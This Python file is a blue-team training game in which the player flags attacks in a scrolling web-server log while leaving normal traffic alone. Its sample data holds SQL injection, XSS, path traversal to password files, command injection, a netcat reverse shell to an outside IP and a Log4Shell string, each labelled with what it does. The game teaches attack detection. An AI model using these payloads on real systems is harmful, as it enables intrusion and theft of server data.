# SnakeByte OS - Log Hunter: web-server logs scroll past like `tail -f`. Flag the attacks
# (SQL injection, XSS, path traversal, command injection, brute force...) before they
# scroll away, but don't flag normal traffic. Blue-team training.
import random, time
from pyos import gfx, sfx, prof, ui
from pyos.theme import T
from pyos.gfx import W, H, SMALL, BOLD, TINY
from pyos.games.common import Game

NORMAL = ('GET /index.html 200', 'GET /img/logo.png 200', 'GET /css/site.css 200',
          'POST /login 200 user=amy', 'GET /shop?item=42 200', 'GET /search?q=python 200',
          'GET /about 200', 'GET /favicon.ico 404', 'POST /cart/add 200', 'GET /blog/page/2 200',
          'login OK user=sam', 'login FAIL user=amy x1', 'GET /api/score?id=7 200',
          'GET /robots.txt 200', 'GET /search?q=cat+gifs 200', 'POST /comment 200 len=88',
          'GET /js/app.js 304', 'GET /profile?u=zoe 200', 'logout user=sam', 'GET /shop?page=3 200')

# (log line, attack name, what it does)
ATTACKS = (
    ("GET /item?id=1' OR '1'='1", 'SQLi', "SQL injection: makes the password check always true"),
    ("POST /login user=admin'--", 'SQLi', "SQL injection: -- comments out the password check"),
    ('GET /p?id=1 UNION SELECT pass', 'SQLi', "SQL injection: UNION SELECT dumps other tables"),
    ('GET /search?q=<script>alert(1)', 'XSS', "XSS: injects JavaScript into the page"),
    ('POST /comment <img onerror=steal()>', 'XSS', "Stored XSS: steals the cookies of every reader"),
    ('GET /../../etc/passwd 403', 'Traversal', "Path traversal: ../ climbs out of the web folder"),
    ('GET /dl?f=../../../etc/shadow', 'Traversal', "Path traversal after the password hashes"),
    ('GET /ping?ip=1.1.1.1;id', 'CmdInject', "Command injection: ; runs a second shell command"),
    ('GET /dns?h=x|nc -e sh 6.6.6.6', 'CmdInject', "Reverse shell: hands the server to the attacker"),
    ('login FAIL user=admin x50', 'BruteForce', "50 failures in a row: password guessing"),
    ('login FAIL user=root x200', 'BruteForce', "Brute force on root. Lock out + use keys!"),
    ('GET /.env 404 ua=scanner', 'Recon', "Bots hunt for leaked .env files full of secrets"),
    ('GET /.git/config 403', 'Recon', "An exposed .git folder leaks all the source code"),
    ('GET /admin.php ua=sqlmap', 'Recon', "sqlmap is an attack tool. Someone is probing"),
    ('GET / ua=${jndi:ldap://x.io/a}', 'Log4Shell', "Log4Shell: tricks Java logging into running code"),
    ('POST /upload shell.php 200', 'WebShell', "A .php upload = web shell = server takeover"),
)

ROWS = 9
RY = 26
RH = 10


class LogHunt(Game):
    NAME = 'LOGHUNT'
    HI = 'loghunt'

    def __init__(self, os):
        super().__init__(os)
        self.lines = []            # [ip, text, attack_idx or -1, state] state: 0 / 'ok' / 'bad'
        self.cur = ROWS // 2
        self.caught = 0
        self.since_attack = 0
        self.t_push = time.ticks_ms()
        for _ in range(ROWS):
            self.push(True)

    def interval(self):
        return max(520, 1250 - self.caught * 22)

    def push(self, calm=False):
        r = random.random()
        if not calm and (self.since_attack >= 5 or (self.since_attack >= 1 and r < 0.3)):
            a = random.randint(0, len(ATTACKS) - 1)
            ip = '%d.%d.%d.%d' % (random.choice((45, 91, 103, 185, 203)), random.randint(0, 255),
                                  random.randint(0, 255), random.randint(1, 254))
            self.lines.append([ip, ATTACKS[a][0], a, 0])
            self.since_attack = 0
        else:
            ip = '10.0.0.%d' % random.randint(2, 60) if random.random() < 0.5 else \
                '%d.%d.%d.%d' % (random.randint(60, 220), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))
            self.lines.append([ip, random.choice(NORMAL), -1, 0])
            self.since_attack += 1
        if len(self.lines) > ROWS:
            gone = self.lines.pop(0)
            if gone[2] >= 0 and not gone[3]:
                a = ATTACKS[gone[2]]
                self.say('MISSED %s! %s' % (a[1], a[2]), T.bad)
                self.miss()

    def play_key(self, k, n):
        if n == 'UP':
            self.cur = max(0, self.cur - 1)
            sfx.play('move')
        elif n == 'DOWN':
            self.cur = min(ROWS - 1, self.cur + 1)
            sfx.play('move')
        elif n == 'OK' or k in ('f', 'x'):
            self.flag()

    def flag(self):
        if self.cur >= len(self.lines):
            return
        ln = self.lines[self.cur]
        if ln[3]:
            return
        y = RY + self.cur * RH + 4
        if ln[2] >= 0:
            ln[3] = 'ok'
            a = ATTACKS[ln[2]]
            gain = self.hit(10)
            self.caught += 1
            prof.stat('attacks_caught')
            if prof.d['stats'].get('attacks_caught', 0) >= 25:
                prof.badge('loghunt')
            self.say('+%d %s' % (gain, a[2]), T.good)
            sfx.play('coin')
            self.burst(200, y, 12)
            self.os.byte.react('happy', time.ticks_ms())
        else:
            ln[3] = 'bad'
            self.say('False alarm! That is normal traffic', T.bad)
            self.miss()

    def tick(self, now):
        if self.over:
            return True
        if time.ticks_diff(now, self.t_push) > self.interval():
            self.t_push = now
            self.push()
        return True

    def help(self):
        return ("This is a live web-server log. Move with ; . and press ENTER to flag an attack "
                "before it scrolls off the top. Look for quotes and SQL words, <script>, ../, "
                "; or | in a URL, piles of failed logins, attack tools and weird uploads.")

    def summary(self):
        return 'attacks caught %d   best streak %d' % (self.caught, self.best_streak)

    def draw_game(self, now):
        gfx.fill(T.black)
        self.hud('caught %d' % self.caught)
        gfx.rect(0, 14, W, 11, T.bg2)
        gfx.text('$ tail -f /var/log/web/access.log', 3, 15, T.good, SMALL)
        dx = self.shake_dx()
        # slide the text up as time passes since the last line arrived
        prog = min(1.0, time.ticks_diff(now, self.t_push) / 140)
        off = int((1 - prog) * RH)
        gfx.clip(0, RY, W, ROWS * RH)
        cy = RY + self.cur * RH
        gfx.rect(0, cy, W, RH, gfx.mix(T.acc, T.black, 0.75))
        for i, ln in enumerate(self.lines):
            y = RY + i * RH + off
            st = ln[3]
            if st == 'ok':
                gfx.rect(0, y, W, RH, gfx.mix(T.good, T.black, 0.7))
            elif st == 'bad':
                gfx.rect(0, y, W, RH, gfx.mix(T.bad, T.black, 0.7))
            gfx.text(ln[0][:13], dx + 1, y + 2, T.dim, TINY)
            gfx.text(ln[1][:31], dx + 55, y, T.fg if not st else T.white, SMALL)
            if st == 'ok':
                tag = ATTACKS[ln[2]][1]
                tw = gfx.tw(tag, TINY) + 6
                gfx.rrect(W - tw - 2, y + 1, tw, RH - 2, 2, T.good)
                gfx.text(tag, W - tw + 1, y + 2, T.black, TINY)
        gfx.clip()
        gfx.rect(0, cy, 2, RH, T.acc)
        self.draw_msg()
